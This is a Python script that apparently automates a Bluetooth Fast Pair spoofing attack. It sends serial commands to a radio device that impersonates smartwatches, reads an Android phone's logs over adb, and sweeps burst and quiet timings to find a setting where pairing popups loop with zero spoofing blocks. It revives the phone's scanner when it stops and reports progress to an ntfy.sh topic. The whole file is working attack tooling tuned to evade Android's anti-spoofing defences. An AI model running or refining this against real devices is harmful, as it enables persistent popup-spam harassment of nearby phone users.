#!/usr/bin/env python3
"""UNATTENDED self-healing equilibrium sweep for the WATCH rolling mode (0x0A).

Universal Fast Pair watch cards (TAG Heuer/TicWatch) rolling through the proven scheduler, with
duty-cycle pacing. Hunts the burst/quiet/cast where the rate/reputation accumulator fully decays
each cycle -> popups loop with no blocks. Warm cache (real-world). SELF-HEALING: each config is
warmup-checked (a popup must appear within WARMUP s); if the Nearby scanner went dead (0 popups),
it revives via BT toggle and retries the config (up to RETRIES). ntfy throughout.
"""
import time, subprocess, serial, os, traceback

PORT = "COM22"
ADB = r"C:\Users\Timot\AppData\Local\Microsoft\WinGet\Packages\Google.PlatformTools_Microsoft.Winget.Source_8wekyb3d8bbwe\platform-tools\adb.exe"
NTFY = "ntfy.sh/gfhb-drones-48c5978f93e6d148"
LOG  = os.path.join(os.path.dirname(os.path.abspath(__file__)), "watch_sweep_results.log")

ATTACK, DWELL, IV = 0x0A, 4, 20     # 0x0A = watch rolling
WINDOW, CONFIRM, WARMUP, RETRIES = 540, 720, 100, 2
# (burst, quiet, cast) ladder: raise quiet first, then shorten burst, then try a bigger cast.
LADDER = [(50,30,2),(50,45,2),(50,60,2),(40,60,2),(40,90,2),(50,60,3)]

def ntfy(msg, title="SleazyCrow watch", prio=None):
    try:
        a = ["curl","-s","-m","15",NTFY,"-H",f"Title: {title}","-d",msg]
        if prio: a[5:5] = ["-H", f"Priority: {prio}"]
        subprocess.run(a, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except Exception: pass

def logline(s):
    print(s, flush=True)
    try:
        with open(LOG, "a", encoding="utf-8") as f: f.write(s + "\n")
    except Exception: pass

def sh(*a):
    subprocess.run([ADB, *a], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

def frame(p):
    b = bytes([0xAA,0x01,0,0,1,len(p)&0xFF,(len(p)>>8)&0xFF]) + p
    x = 0
    for z in b: x ^= z
    return b + bytes([x])

def nearby_alive():
    out = subprocess.run([ADB,"logcat","-d","-t","1500"], capture_output=True, text=True, errors="replace").stdout
    return out.count("NearbyDiscovery") > 3

def ensure_scanner():
    sh("shell","input","keyevent","KEYCODE_WAKEUP"); sh("shell","wm","dismiss-keyguard")
    sh("shell","svc","power","stayon","usb"); sh("logcat","-c"); time.sleep(4)
    if nearby_alive(): return True
    sh("shell","svc","bluetooth","disable"); time.sleep(3)
    sh("shell","svc","bluetooth","enable");  time.sleep(10)
    sh("logcat","-c"); time.sleep(12)
    return nearby_alive()

def stop_attack():
    try:
        s = serial.Serial(PORT,115200,timeout=0.2); time.sleep(3.5)
        s.write(frame(bytes([0x78]))); s.flush(); time.sleep(0.3); s.close()
    except Exception as e: logline(f"  (stop warn {e})")

def start_attack(burst, quiet, cast):
    s = serial.Serial(PORT,115200,timeout=0.2); time.sleep(3.5); s.reset_input_buffer()
    s.write(frame(bytes([0x7A,IV,cast,0,DWELL,45,burst,quiet]))); s.flush(); time.sleep(0.3)
    s.write(frame(bytes([0x77,ATTACK]))); s.flush(); time.sleep(0.4); s.close()

def capture(window):
    """Count popups/blocks per 30s; return dict. Warmup: first_pop time."""
    sh("logcat","-c")
    nb = window//30 + 1
    bpop=[0]*nb; bblk=[0]*nb; pops=blks=0; first_pop=first_blk=None
    p = subprocess.Popen([ADB,"logcat","-v","brief"], stdout=subprocess.PIPE, text=True, errors="replace")
    t0=time.time()
    try:
        while time.time()-t0 < window:
            line = p.stdout.readline()
            if not line:
                if time.time()-t0>=window: break
                continue
            low=line.lower()
            if "fastpair" not in low and "nearby" not in low and "halfsheet" not in low: continue
            el=time.time()-t0; b=int(el//30)
            if b>=nb: continue
            if "should trigger a half sheet" in low:
                pops+=1; bpop[b]+=1
                if first_pop is None: first_pop=el
            elif "spoofing" in low or "blocking" in low:
                blks+=1; bblk[b]+=1
                if first_blk is None: first_blk=el
    finally:
        p.terminate()
    return dict(pops=pops,blks=blks,first_pop=first_pop,first_blk=first_blk,bpop=bpop[:window//30],bblk=bblk[:window//30])

def run_cfg(burst, quiet, cast, window):
    """Run one config with self-heal: ensure scanner, start, warmup-verify, retry if dead."""
    for attempt in range(RETRIES+1):
        ensure_scanner()
        start_attack(burst, quiet, cast)
        # warmup: watch first WARMUP s; a popup must appear or the scanner is dead -> retry
        sh("logcat","-c")
        p = subprocess.Popen([ADB,"logcat","-v","brief"], stdout=subprocess.PIPE, text=True, errors="replace")
        t0=time.time(); got=False
        while time.time()-t0 < WARMUP:
            line=p.stdout.readline()
            if not line:
                if time.time()-t0>=WARMUP: break
                continue
            if "should trigger a half sheet" in line.lower(): got=True; break
        p.terminate()
        if got:
            # warmup popup seen; capture the remaining window
            r = capture(window - WARMUP)
            r["warmup_s"] = round(time.time()-t0)
            return r
        logline(f"    warmup{attempt}: no popup in {WARMUP}s (scanner dead?) -> revive+retry")
        stop_attack()
        sh("shell","svc","bluetooth","disable"); time.sleep(3); sh("shell","svc","bluetooth","enable"); time.sleep(12)
    return None  # never warmed up

def main():
    open(LOG,"a",encoding="utf-8").write(f"\n===== WATCH SWEEP {time.strftime('%Y-%m-%d %H:%M:%S')} =====\n")
    ntfy(f"WATCH sweep START (0x0A): {len(LADDER)} configs x {WINDOW//60}min, self-healing. Finding equilibrium.", prio="default")
    results=[]; ideal=None
    for i,(burst,quiet,cast) in enumerate(LADDER):
        tag=f"W burst{burst}/quiet{quiet}/cast{cast}"
        try:
            logline(f"\n[{i+1}/{len(LADDER)}] {tag}  {time.strftime('%H:%M:%S')}")
            r = run_cfg(burst,quiet,cast,WINDOW)
            if r is None:
                logline(f"  {tag}: SCANNER DEAD after retries - skipped"); ntfy(f"[{i+1}] {tag}: scanner dead, skipped"); continue
            verd = "NO BLOCKS (candidate)" if r["blks"]==0 else f"trips {r['first_blk']:.0f}s"
            logline(f"  {tag}: pops={r['pops']} ({r['pops']*60.0/(WINDOW-WARMUP):.1f}/min) blocks={r['blks']} -> {verd}")
            logline(f"    pop/30s {r['bpop']}"); logline(f"    blk/30s {r['bblk']}")
            ntfy(f"[{i+1}/{len(LADDER)}] {tag}: {r['pops']} pops, {r['blks']} blk, {verd}")
            results.append((burst,quiet,cast,r))
            if r["blks"]==0 and r["pops"]>3:
                logline(f"  -> CANDIDATE, confirm {CONFIRM//60}min..."); ntfy(f"Candidate {tag} clean - confirming {CONFIRM//60}min")
                time.sleep(180)
                rc = run_cfg(burst,quiet,cast,CONFIRM)
                if rc and rc["blks"]==0 and rc["pops"]>3:
                    ideal=(burst,quiet,cast,rc)
                    logline(f"\n*** WATCH IDEAL: {tag} {rc['pops']} pops 0 blocks over {CONFIRM//60}min ***")
                    ntfy(f"WATCH EQUILIBRIUM: {tag} ran {CONFIRM//60}min, {rc['pops']} pops, ZERO blocks!", title="SleazyCrow IDEAL", prio="high")
                    break
                else:
                    cv = "dead" if rc is None else (f"tripped {rc['first_blk']:.0f}s" if rc['first_blk'] else "?")
                    logline(f"  confirm {tag}: {cv}"); ntfy(f"Confirm {tag}: {cv} - continuing")
        except Exception as e:
            logline(f"  !! {tag} error {e}\n{traceback.format_exc()}"); ntfy(f"{tag} ERROR {e}", prio="high")
            try: stop_attack()
            except Exception: pass
        if i < len(LADDER)-1 and ideal is None:
            cd = 240 if (results and results[-1][3]["blks"]>0) else 150
            logline(f"  ...cooldown {cd}s..."); time.sleep(cd)

    logline("\n===== WATCH SWEEP SUMMARY =====")
    for burst,quiet,cast,r in results:
        v = "INDEFINITE" if r["blks"]==0 else f"trips {r['first_blk']:.0f}s"
        logline(f"  burst{burst}/quiet{quiet}/cast{cast}: {r['pops']:>3} pops {r['blks']:>3} blk -> {v}")
    if ideal:
        b,q,c,rc=ideal
        msg=f"WATCH IDEAL = burst{b}/quiet{q}/cast{c}: {rc['pops']} pops, 0 blocks over {CONFIRM//60}min. Equilibrium!"
    elif results:
        best=max(results,key=lambda t:(t[3]['first_blk'] or 1e9))
        b,q,c,r=best
        msg=f"No full equilibrium. Best = burst{b}/quiet{q}/cast{c} (first block {r['first_blk']:.0f}s, {r['pops']} pops)."
    else:
        msg="WATCH sweep: no valid results (scanner issues)."
    logline("\n"+msg); ntfy(msg, title="SleazyCrow WATCH DONE", prio="high")

if __name__ == "__main__":
    try: main()
    except Exception as e:
        logline(f"FATAL {e}\n{traceback.format_exc()}"); ntfy(f"WATCH sweep FATAL {e}", prio="high")
